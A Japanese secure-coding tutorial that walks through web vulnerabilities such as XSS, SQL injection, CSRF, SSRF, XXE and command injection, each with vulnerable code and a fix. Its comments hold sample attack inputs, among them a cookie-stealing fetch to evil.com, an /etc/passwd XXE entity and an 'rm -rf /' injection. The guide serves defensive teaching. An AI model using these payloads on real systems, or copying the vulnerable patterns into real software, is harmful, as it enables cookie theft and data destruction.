# セキュリティ脆弱性

Webアプリケーションに存在する代表的な脆弱性とその対策を学びます。
OWASP Top 10をベースに、実例とともに解説します。

## 🎯 OWASP Top 10

OWASP (Open Web Application Security Project) が発表する、最も重要なWebアプリケーション脆弱性のトップ10。

## 🔴 XSS (Cross-Site Scripting / クロスサイトスクリプティング)

### XSS とは
**読み**: エックスエスエス、クロスサイトスクリプティング
**意味**: 攻撃者が悪意のあるスクリプトを注入し、他のユーザーのブラウザで実行させる脆弱性

### 脆弱なコード例

```javascript
// ❌ 危険: ユーザー入力をそのまま表示
function displayComment(comment) {
  document.getElementById('comments').innerHTML = comment;
}

// 攻撃者が以下を入力すると...
// <script>alert(document.cookie)</script>
// または
// <img src=x onerror="fetch('https://evil.com?cookie='+document.cookie)">
```

```jsx
// ❌ React でも危険
function CommentComponent({ comment }) {
  return <div dangerouslySetInnerHTML={{ __html: comment }} />;
}
```

### 対策

```javascript
// ✅ 安全: エスケープして表示
function displayComment(comment) {
  const div = document.getElementById('comments');
  const p = document.createElement('p');
  p.textContent = comment;  // textContentは自動エスケープ
  div.appendChild(p);
}
```

```jsx
// ✅ React は自動エスケープ
function CommentComponent({ comment }) {
  return <div>{comment}</div>;  // 自動的にエスケープされる
}
```

```python
# ✅ Python (Flask) でエスケープ
from flask import render_template, escape

@app.route('/comment')
def show_comment():
    comment = request.args.get('comment')
    return render_template('comment.html', comment=escape(comment))
```

**XSSの種類**:
1. **Reflected XSS**: URLパラメータなどから即座に実行
2. **Stored XSS**: データベースに保存され、他のユーザーが閲覧時に実行
3. **DOM-based XSS**: JavaScriptコード内で発生

---

## 🔴 SQL Injection (SQLインジェクション)

### SQL Injection とは
**読み**: エスキューエル インジェクション
**意味**: 悪意のあるSQL文を注入して、データベースを不正に操作する攻撃

### 脆弱なコード例

```javascript
// ❌ 危険: ユーザー入力を直接SQL文に埋め込む
app.get('/user', (req, res) => {
  const userId = req.query.id;
  const query = `SELECT * FROM users WHERE id = ${userId}`;
  // id=1 OR 1=1 とすると全ユーザー情報が取得される
  db.query(query, (err, results) => {
    res.json(results);
  });
});
```

```python
# ❌ 危険
user_id = request.args.get('id')
query = f"SELECT * FROM users WHERE id = {user_id}"
cursor.execute(query)
```

### 対策

```javascript
// ✅ 安全: プレースホルダーを使う
app.get('/user', (req, res) => {
  const userId = req.query.id;
  const query = 'SELECT * FROM users WHERE id = ?';
  db.query(query, [userId], (err, results) => {
    res.json(results);
  });
});
```

```python
# ✅ 安全: パラメータ化クエリ
user_id = request.args.get('id')
query = "SELECT * FROM users WHERE id = %s"
cursor.execute(query, (user_id,))
```

```javascript
// ✅ ORMを使う（Prisma）
const user = await prisma.user.findUnique({
  where: { id: parseInt(userId) }
});
```

**防御策**:
- プレースホルダー・パラメータ化クエリを使う
- ORMを使う
- 入力値のバリデーション
- 最小権限の原則（データベースユーザーの権限を制限）

---

## 🔴 CSRF (Cross-Site Request Forgery / クロスサイトリクエストフォージェリ)

### CSRF とは
**読み**: シーエスアールエフ、シーサーフ
**意味**: ユーザーが意図しないリクエストを強制的に送信させる攻撃

### 攻撃例

```html
<!-- 攻撃者のサイト evil.com -->
<img src="https://bank.com/transfer?to=attacker&amount=10000" />

<!-- ユーザーが bank.com にログイン中なら、勝手に送金される -->
```

### 対策

```javascript
// ✅ CSRFトークンを使う
const csrf = require('csurf');
const csrfProtection = csrf({ cookie: true });

app.get('/form', csrfProtection, (req, res) => {
  res.render('form', { csrfToken: req.csrfToken() });
});

app.post('/transfer', csrfProtection, (req, res) => {
  // CSRFトークンが検証される
  // 正当なリクエストのみ処理
});
```

```html
<!-- フォームにCSRFトークンを埋め込む -->
<form method="POST" action="/transfer">
  <input type="hidden" name="_csrf" value="{{ csrfToken }}">
  <input type="text" name="to">
  <input type="number" name="amount">
  <button type="submit">送金</button>
</form>
```

**その他の対策**:
- SameSite Cookie属性を使う
- Refererヘッダーを検証
- 重要な操作は再認証を求める

---

## 🔴 SSRF (Server-Side Request Forgery)

### SSRF とは
**読み**: エスエスアールエフ
**意味**: サーバー側から任意のリクエストを送信させる攻撃。内部ネットワークへのアクセスなどに悪用される

### 脆弱なコード例

```javascript
// ❌ 危険: ユーザー指定のURLにアクセス
app.get('/fetch', async (req, res) => {
  const url = req.query.url;
  const response = await fetch(url);
  // url=http://localhost:6379/... とすると
  // 内部のRedisサーバーなどにアクセスできる
  res.send(await response.text());
});
```

### 対策

```javascript
// ✅ 安全: URLをホワイトリストで検証
const ALLOWED_DOMAINS = ['api.example.com', 'cdn.example.com'];

app.get('/fetch', async (req, res) => {
  const url = new URL(req.query.url);

  // ホワイトリストチェック
  if (!ALLOWED_DOMAINS.includes(url.hostname)) {
    return res.status(400).send('Invalid domain');
  }

  // ローカルネットワークへのアクセスを禁止
  if (url.hostname === 'localhost' || url.hostname.startsWith('192.168.')) {
    return res.status(400).send('Access denied');
  }

  const response = await fetch(url.toString());
  res.send(await response.text());
});
```

**防御策**:
- URLをホワイトリストで検証
- ローカルIPアドレスへのアクセスを禁止
- ネットワークセグメンテーション

---

## 🔴 認証・セッション管理の不備

### よくある問題

#### 1. 弱いパスワードポリシー
```javascript
// ❌ 短いパスワードを許可
function validatePassword(password) {
  return password.length >= 4;
}

// ✅ 強力なパスワードポリシー
function validatePassword(password) {
  return password.length >= 12 &&
         /[a-z]/.test(password) &&
         /[A-Z]/.test(password) &&
         /[0-9]/.test(password) &&
         /[^a-zA-Z0-9]/.test(password);
}
```

#### 2. パスワードの平文保存
```javascript
// ❌ 絶対にダメ: 平文保存
db.query('INSERT INTO users (email, password) VALUES (?, ?)',
  [email, password]);

// ✅ 必ずハッシュ化
const bcrypt = require('bcrypt');
const saltRounds = 12;

const hashedPassword = await bcrypt.hash(password, saltRounds);
db.query('INSERT INTO users (email, password_hash) VALUES (?, ?)',
  [email, hashedPassword]);

// ログイン時の検証
const isValid = await bcrypt.compare(inputPassword, storedHash);
```

#### 3. セッション固定攻撃
```javascript
// ✅ ログイン成功時にセッションIDを再生成
app.post('/login', (req, res) => {
  // 認証処理
  if (validUser) {
    req.session.regenerate((err) => {
      req.session.userId = user.id;
      res.redirect('/dashboard');
    });
  }
});
```

---

## 🔴 機密情報の露出

### よくある問題

```javascript
// ❌ APIキーをコードに直接記述
const API_KEY = 'sk-1234567890abcdef';

// ❌ Gitに.envをコミット
// .env
API_KEY=sk-1234567890abcdef
DATABASE_PASSWORD=mypassword
```

### 対策

```javascript
// ✅ 環境変数を使う
require('dotenv').config();
const API_KEY = process.env.API_KEY;

// .gitignoreに追加
// .gitignore
.env
.env.local
```

```javascript
// ✅ エラーメッセージで機密情報を漏らさない
app.use((err, req, res, next) => {
  // ❌ スタックトレースを表示
  // res.status(500).send(err.stack);

  // ✅ 本番環境では一般的なメッセージのみ
  if (process.env.NODE_ENV === 'production') {
    res.status(500).send('Internal Server Error');
  } else {
    res.status(500).send(err.stack);
  }
});
```

---

## 🔴 XXE (XML External Entity)

### XXE とは
**読み**: エックスエックスイー
**意味**: XMLパーサーの脆弱性を悪用し、外部エンティティを読み込ませる攻撃

### 脆弱なコード例

```javascript
// ❌ 危険: XMLパーサーが外部エンティティを許可
const xml2js = require('xml2js');
const parser = new xml2js.Parser();

app.post('/upload-xml', (req, res) => {
  parser.parseString(req.body, (err, result) => {
    res.json(result);
  });
});

// 攻撃者が以下のXMLを送信
// <?xml version="1.0"?>
// <!DOCTYPE foo [
//   <!ENTITY xxe SYSTEM "file:///etc/passwd">
// ]>
// <data>&xxe;</data>
```

### 対策

```javascript
// ✅ 外部エンティティを無効化
const xml2js = require('xml2js');
const parser = new xml2js.Parser({
  explicitCharkey: true,
  explicitArray: false,
  // 外部エンティティを無効化
  xmlns: false
});

// または、XMLの代わりにJSONを使う
```

---

## 🔴 安全でないデシリアライゼーション

### 問題

```javascript
// ❌ 危険: 信頼できないデータをdeserialize
const userData = req.cookies.user;
const user = eval(userData);  // 絶対にダメ！

// ❌ これも危険
const user = JSON.parse(userData);
doSomething(user);  // userの型をチェックしない
```

### 対策

```javascript
// ✅ 安全: バリデーション
const { z } = require('zod');

const UserSchema = z.object({
  id: z.number(),
  name: z.string(),
  email: z.string().email()
});

const userData = req.cookies.user;
try {
  const user = UserSchema.parse(JSON.parse(userData));
  // 安全に使える
} catch (error) {
  res.status(400).send('Invalid user data');
}
```

---

## 🔴 コマンドインジェクション

### 問題

```javascript
// ❌ 危険: ユーザー入力をコマンドに使う
const { exec } = require('child_process');

app.get('/ping', (req, res) => {
  const host = req.query.host;
  exec(`ping -c 4 ${host}`, (err, stdout) => {
    // host=google.com; rm -rf / とされると危険
    res.send(stdout);
  });
});
```

### 対策

```javascript
// ✅ 安全: 入力をバリデーション
const { exec } = require('child_process');

app.get('/ping', (req, res) => {
  const host = req.query.host;

  // ホスト名の検証
  if (!/^[a-zA-Z0-9.-]+$/.test(host)) {
    return res.status(400).send('Invalid host');
  }

  // 配列形式で引数を渡す（execFileを使う）
  execFile('ping', ['-c', '4', host], (err, stdout) => {
    res.send(stdout);
  });
});
```

---

## 💡 セキュアコーディングのベストプラクティス

### 1. 入力値の検証
```javascript
// すべてのユーザー入力を疑う
const { z } = require('zod');

const schema = z.object({
  email: z.string().email(),
  age: z.number().min(0).max(150)
});

const result = schema.safeParse(req.body);
if (!result.success) {
  return res.status(400).json(result.error);
}
```

### 2. 出力のエスケープ
```javascript
// コンテキストに応じた適切なエスケープ
import DOMPurify from 'dompurify';

// HTMLコンテキスト
const clean = DOMPurify.sanitize(dirty);

// JavaScriptコンテキスト
const escaped = JSON.stringify(data);
```

### 3. 最小権限の原則
```javascript
// データベースユーザーは必要最小限の権限のみ
// 例: アプリケーション用ユーザーにDROP権限は不要
```

### 4. セキュリティヘッダー
```javascript
const helmet = require('helmet');
app.use(helmet());
```

### 5. 依存関係の脆弱性チェック
```bash
# npm audit で脆弱性をチェック
npm audit

# 自動修正
npm audit fix

# Snyk などのツールを使う
npx snyk test
```

---

## 🔗 関連用語

- [認証・認可](./auth.md) - 安全な認証システムの実装
- [HTTPS](../web/http.md) - 通信の暗号化
- [テスト](../advanced/testing.md) - セキュリティテスト

---

## 📚 参考リソース

- OWASP Top 10: https://owasp.org/www-project-top-ten/
- OWASP Cheat Sheet Series: https://cheatsheetseries.owasp.org/
- CWE (Common Weakness Enumeration): https://cwe.mitre.org/
